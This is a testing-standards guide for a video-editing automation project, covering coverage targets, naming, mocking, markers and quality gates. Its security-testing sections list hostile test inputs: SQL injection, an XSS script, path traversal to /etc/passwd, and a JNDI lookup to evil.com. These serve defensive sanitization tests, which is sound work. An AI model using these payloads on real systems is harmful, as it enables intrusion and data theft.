# 🎯 AutoResolve V5.0 - Testing Standards

**Enterprise-grade testing standards for Apple-quality code**

---

## 🏆 Core Principles

1. **Quality Over Speed** - Tests must be reliable, not fast
2. **Comprehensive Coverage** - 90%+ target for critical code
3. **Clear Intent** - Tests are documentation
4. **Independent Tests** - No interdependencies
5. **Fast Feedback** - <5 minutes for unit tests

---

## 📊 Coverage Requirements

### **Minimum Coverage Targets**

| Code Type | Minimum | Target | Rationale |
|-----------|---------|--------|-----------|
| Security code | 95% | 100% | Zero tolerance for security bugs |
| Auth/User management | 95% | 100% | Critical for data protection |
| Core business logic | 85% | 95% | Core functionality must work |
| API endpoints | 80% | 90% | User-facing interfaces |
| AI/ML code | 70% | 85% | Non-deterministic, harder to test |
| Utilities | 75% | 90% | Widely used, must be reliable |
| **Overall Project** | **80%** | **90%** | **Enterprise standard** |

### **What Must Be 100% Covered**

- All security validators
- All authentication logic
- All input validation
- All error handling paths
- All data sanitization

---

## ✍️ Test Writing Standards

### **1. Test Structure - AAA Pattern**

```python
def test_feature_does_something():
    """Every test follows Arrange-Act-Assert pattern"""
    
    # Arrange - Set up test data and mocks
    user = create_test_user()
    service = AuthService()
    
    # Act - Execute the code being tested
    result = service.authenticate(user.username, "password123")
    
    # Assert - Verify expected outcome
    assert result["success"] is True
    assert "access_token" in result
```

---

### **2. Test Naming Convention**

```python
# Pattern: test_<component>_<behavior>_<expected_outcome>

# ✅ GOOD
def test_auth_service_authenticates_valid_user():
def test_auth_service_rejects_invalid_password():
def test_caption_generator_creates_srt_format():
def test_export_queue_processes_jobs_in_order():

# ❌ BAD
def test_auth():
def test1():
def test_function():
def my_test():
```

---

### **3. Documentation Requirements**

```python
def test_complex_scenario():
    """
    Test that the system handles edge case X correctly.
    
    Given: A video with multiple audio tracks
    When: Processing silence detection
    Then: Each track should be analyzed independently
    And: Results should be merged correctly
    
    This is a regression test for issue #123.
    """
    pass
```

---

### **4. Assertion Messages**

```python
# ✅ GOOD - Clear error messages
assert len(results) == 5, f"Expected 5 results, got {len(results)}"
assert user.role == "admin", f"User {user.id} should be admin, got {user.role}"

# ❌ BAD - No context
assert len(results) == 5
assert user.role == "admin"
```

---

### **5. Test Size Guidelines**

```python
# Unit Test - Small
# • Tests single function/method
# • All dependencies mocked
# • Execution < 1 second
# • 10-30 lines of code

@pytest.mark.unit
def test_calculate_discount():
    result = calculate_discount(100, 0.1)
    assert result == 90

# Integration Test - Medium
# • Tests multiple components
# • Some real dependencies
# • Execution 1-10 seconds
# • 30-100 lines of code

@pytest.mark.integration
def test_user_registration_flow():
    # Register user
    user_id = register_user("john@example.com")
    
    # Verify in database
    user = db.get_user(user_id)
    assert user.email == "john@example.com"
    
    # Verify email sent
    assert email_service.sent_count == 1

# E2E Test - Large
# • Tests entire workflow
# • All real dependencies
# • Execution 10+ seconds
# • 100+ lines of code

@pytest.mark.e2e
def test_complete_video_pipeline():
    # Upload video
    # Process through pipeline
    # Verify output
    # Check all side effects
    pass
```

---

## 🎨 Test Organization

### **Directory Structure**

```
tests/
├── conftest.py                    # Shared fixtures
├── __init__.py
│
├── unit/                          # Unit tests (fast, isolated)
│   ├── services/
│   ├── ai/
│   └── utils/
│
├── integration/                   # Integration tests
│   ├── test_pipeline.py
│   └── test_export.py
│
├── e2e/                           # End-to-end tests
│   └── test_user_workflows.py
│
└── fixtures/                      # Test data
    ├── videos/
    ├── audio/
    └── data/
```

---

### **Fixture Organization**

```python
# conftest.py - Shared fixtures across all tests

import pytest
from pathlib import Path

@pytest.fixture(scope="session")
def test_data_dir():
    """Path to test fixtures"""
    return Path(__file__).parent / "fixtures"

@pytest.fixture(scope="session")
def test_video(test_data_dir):
    """Small test video (10 seconds)"""
    return test_data_dir / "videos" / "test_10s.mp4"

@pytest.fixture
def mock_resolve():
    """Mock DaVinci Resolve API"""
    from unittest.mock import Mock
    resolve = Mock()
    # Configure mock...
    return resolve

@pytest.fixture
def temp_workspace(tmp_path):
    """Temporary workspace for tests"""
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    return workspace
```

---

## 🔍 What to Test

### **✅ DO Test**

1. **Happy Paths**
   ```python
   def test_user_login_with_valid_credentials():
       result = auth.login("user@example.com", "correct_password")
       assert result["success"]
   ```

2. **Error Cases**
   ```python
   def test_user_login_with_invalid_credentials():
       result = auth.login("user@example.com", "wrong_password")
       assert result["success"] is False
       assert "Invalid credentials" in result["error"]
   ```

3. **Edge Cases**
   ```python
   def test_division_by_zero():
       with pytest.raises(ZeroDivisionError):
           divide(10, 0)
   
   def test_empty_input():
       result = process_text("")
       assert result == ""
   
   def test_null_input():
       result = process_user(None)
       assert result is None
   ```

4. **Boundary Conditions**
   ```python
   def test_pagination_first_page():
       result = get_page(1)
       assert result["page"] == 1
   
   def test_pagination_last_page():
       result = get_page(999999)
       assert result["page"] == result["total_pages"]
   ```

5. **Security Scenarios**
   ```python
   def test_sql_injection_prevented():
       result = db.query(user_input="'; DROP TABLE users; --")
       # Should not execute malicious SQL
   
   def test_xss_sanitized():
       result = sanitize("<script>alert('xss')</script>")
       assert "<script>" not in result
   ```

---

### **❌ DON'T Test**

1. **Third-party libraries** (trust they're tested)
2. **Python built-ins** (e.g., `dict.get()`)
3. **Framework internals** (e.g., FastAPI routing)
4. **Getters/setters** (unless they have logic)
5. **Simple property access** (e.g., `user.name`)

---

## 🎭 Mocking Standards

### **When to Mock**

- External APIs (OpenRouter, DaVinci Resolve)
- Slow operations (AI model inference, video processing)
- Network calls
- Database operations (for unit tests)
- File I/O (when not testing file operations)

### **When NOT to Mock**

- The code you're testing (obviously)
- Simple utilities (if they're fast)
- Database (in integration tests)
- Filesystem (in integration tests)

---

### **Mock Examples**

```python
# 1. Mock external API
@patch('requests.get')
def test_api_call(mock_get):
    mock_get.return_value.json.return_value = {"status": "ok"}
    result = fetch_data()
    assert result["status"] == "ok"

# 2. Mock AI model
@patch('transformers.CLIPModel.from_pretrained')
def test_scene_detection_without_model(mock_clip):
    mock_model = Mock()
    mock_model.encode_image.return_value = np.zeros(512)
    mock_clip.return_value = mock_model
    
    detector = SceneDetector()
    result = detector.detect("image.jpg")
    assert result is not None

# 3. Mock Resolve API
@pytest.fixture
def mock_resolve():
    resolve = Mock()
    project = Mock()
    timeline = Mock()
    
    resolve.GetProjectManager().GetCurrentProject.return_value = project
    project.GetCurrentTimeline.return_value = timeline
    
    return resolve

def test_caption_with_mock_resolve(mock_resolve):
    generator = AutoCaptionGenerator(resolve=mock_resolve)
    generator.add_caption("Hello World", 0, 2)
    
    # Verify Resolve API was called
    mock_resolve.GetProjectManager().GetCurrentProject.assert_called()
```

---

## ⚡ Performance Standards

### **Test Speed Targets**

| Test Type | Target | Maximum | Action if Exceeded |
|-----------|--------|---------|-------------------|
| Unit test | <0.1s | 1s | Mock slow operations |
| Integration | <1s | 10s | Optimize or mark @slow |
| E2E test | <10s | 60s | Mark @slow, run in CI only |

### **Test Suite Targets**

| Suite | Tests | Target Time | Current |
|-------|-------|-------------|---------|
| Fast unit tests | ~200 | <1 min | TBD |
| All unit tests | ~400 | <5 min | TBD |
| Integration tests | ~100 | <15 min | TBD |
| Full suite | ~500 | <30 min | TBD |

---

### **Speed Optimization**

```python
# ❌ SLOW - Loads real model each test
def test_scene_detection():
    detector = SceneDetector()  # Loads 500MB model
    result = detector.detect("image.jpg")

# ✅ FAST - Shared model across tests
@pytest.fixture(scope="module")
def scene_detector():
    """Shared detector for all tests in module"""
    return SceneDetector()

def test_scene_detection(scene_detector):
    result = scene_detector.detect("image.jpg")

# ✅ FASTEST - Mock the model
@patch('src.ai.CLIPModel')
def test_scene_detection_logic(mock_clip):
    # Test logic without loading model
    pass
```

---

## 🔒 Security Testing Standards

### **Required Security Tests**

1. **Input Validation**
   ```python
   @pytest.mark.parametrize("malicious_input", [
       "'; DROP TABLE users; --",
       "<script>alert('xss')</script>",
       "../../../etc/passwd",
       "${jndi:ldap://evil.com/a}",
   ])
   def test_input_sanitization(malicious_input):
       result = sanitize_input(malicious_input)
       assert not is_dangerous(result)
   ```

2. **Authentication**
   ```python
   def test_endpoint_requires_authentication():
       response = client.get("/api/protected")
       assert response.status_code == 401
   
   def test_expired_token_rejected():
       expired_token = create_expired_token()
       response = client.get("/api/protected", 
                           headers={"Authorization": f"Bearer {expired_token}"})
       assert response.status_code == 401
   ```

3. **Authorization**
   ```python
   def test_user_cannot_access_admin_endpoint():
       user_token = login_as("regular_user")
       response = client.get("/api/admin/users",
                           headers={"Authorization": f"Bearer {user_token}"})
       assert response.status_code == 403
   ```

4. **Data Exposure**
   ```python
   def test_password_not_in_api_response():
       response = client.get("/api/user/profile")
       data = response.json()
       assert "password" not in data
       assert "password_hash" not in data
   ```

---

## 📈 Coverage Measurement

### **Required Coverage Reports**

1. **Per-commit** - Coverage delta (did you decrease coverage?)
2. **Per-PR** - Overall coverage and file-by-file breakdown
3. **Daily** - Full coverage report with trends
4. **Release** - Coverage must meet threshold (80%+)

### **Coverage Exclusions**

```python
# Exclude from coverage with comments

def debug_function():  # pragma: no cover
    """Only used in development"""
    print("Debug info")

if __name__ == "__main__":  # pragma: no cover
    main()

if TYPE_CHECKING:  # pragma: no cover
    from typing import Protocol
```

---

## 🏷️ Test Markers

### **Standard Markers**

```python
@pytest.mark.unit          # Fast, isolated unit test
@pytest.mark.integration   # Integration test
@pytest.mark.e2e           # End-to-end test
@pytest.mark.slow          # Takes > 10 seconds
@pytest.mark.fast          # Takes < 1 second
@pytest.mark.ai            # Requires AI models
@pytest.mark.resolve       # Requires DaVinci Resolve
@pytest.mark.gpu           # Requires GPU
@pytest.mark.network       # Requires network access
@pytest.mark.smoke         # Quick validation test
@pytest.mark.security      # Security-related test
@pytest.mark.performance   # Performance benchmark
```

### **Running by Marker**

```bash
# Run only fast tests
pytest -m fast

# Run everything except slow tests
pytest -m "not slow"

# Run unit and integration tests
pytest -m "unit or integration"

# Run security tests only
pytest -m security
```

---

## 🐛 Debugging Failed Tests

### **1. Use Verbose Output**

```bash
pytest -vv                    # Very verbose
pytest -vv --tb=long         # Full tracebacks
pytest -vv --tb=short        # Short tracebacks
pytest -vv --showlocals      # Show local variables
```

### **2. Run Single Test**

```bash
pytest tests/test_file.py::test_function -vv
```

### **3. Drop into Debugger**

```python
def test_something():
    result = complex_function()
    import pdb; pdb.set_trace()  # Debugger starts here
    assert result == expected
```

Or use pytest's built-in debugger:

```bash
pytest --pdb  # Drop into debugger on failure
pytest --trace  # Drop into debugger at start of each test
```

---

## ✅ Pre-commit Checklist

Before committing code, ensure:

- [ ] All tests pass locally
- [ ] New code has tests (aim for 90%+ coverage)
- [ ] Tests follow naming conventions
- [ ] Tests are independent (no order dependencies)
- [ ] Slow tests marked with `@pytest.mark.slow`
- [ ] Test documentation is clear
- [ ] No `print()` statements in tests (use logging)
- [ ] No commented-out tests (delete or fix)
- [ ] Coverage hasn't decreased

---

## 🎯 Quality Gates

### **Pull Request Requirements**

- ✅ All tests pass
- ✅ Coverage >= 80% overall
- ✅ Coverage >= 90% for new code
- ✅ No decrease in coverage from main branch
- ✅ All security tests pass
- ✅ Performance tests within acceptable range

### **Release Requirements**

- ✅ All tests pass (including slow tests)
- ✅ Coverage >= 85% overall
- ✅ All security vulnerabilities addressed
- ✅ Performance benchmarks met
- ✅ Integration tests pass
- ✅ E2E tests pass
- ✅ Manual QA sign-off

---

## 📚 Resources

- **Testing Guide**: `TESTING_GUIDE.md`
- **Coverage Plan**: `FULL_COVERAGE_PLAN.md`
- **Pytest Docs**: https://docs.pytest.org/
- **Coverage.py Docs**: https://coverage.readthedocs.io/

---

**Remember**: Tests are not overhead, they're insurance. Quality over speed, always. 🏆

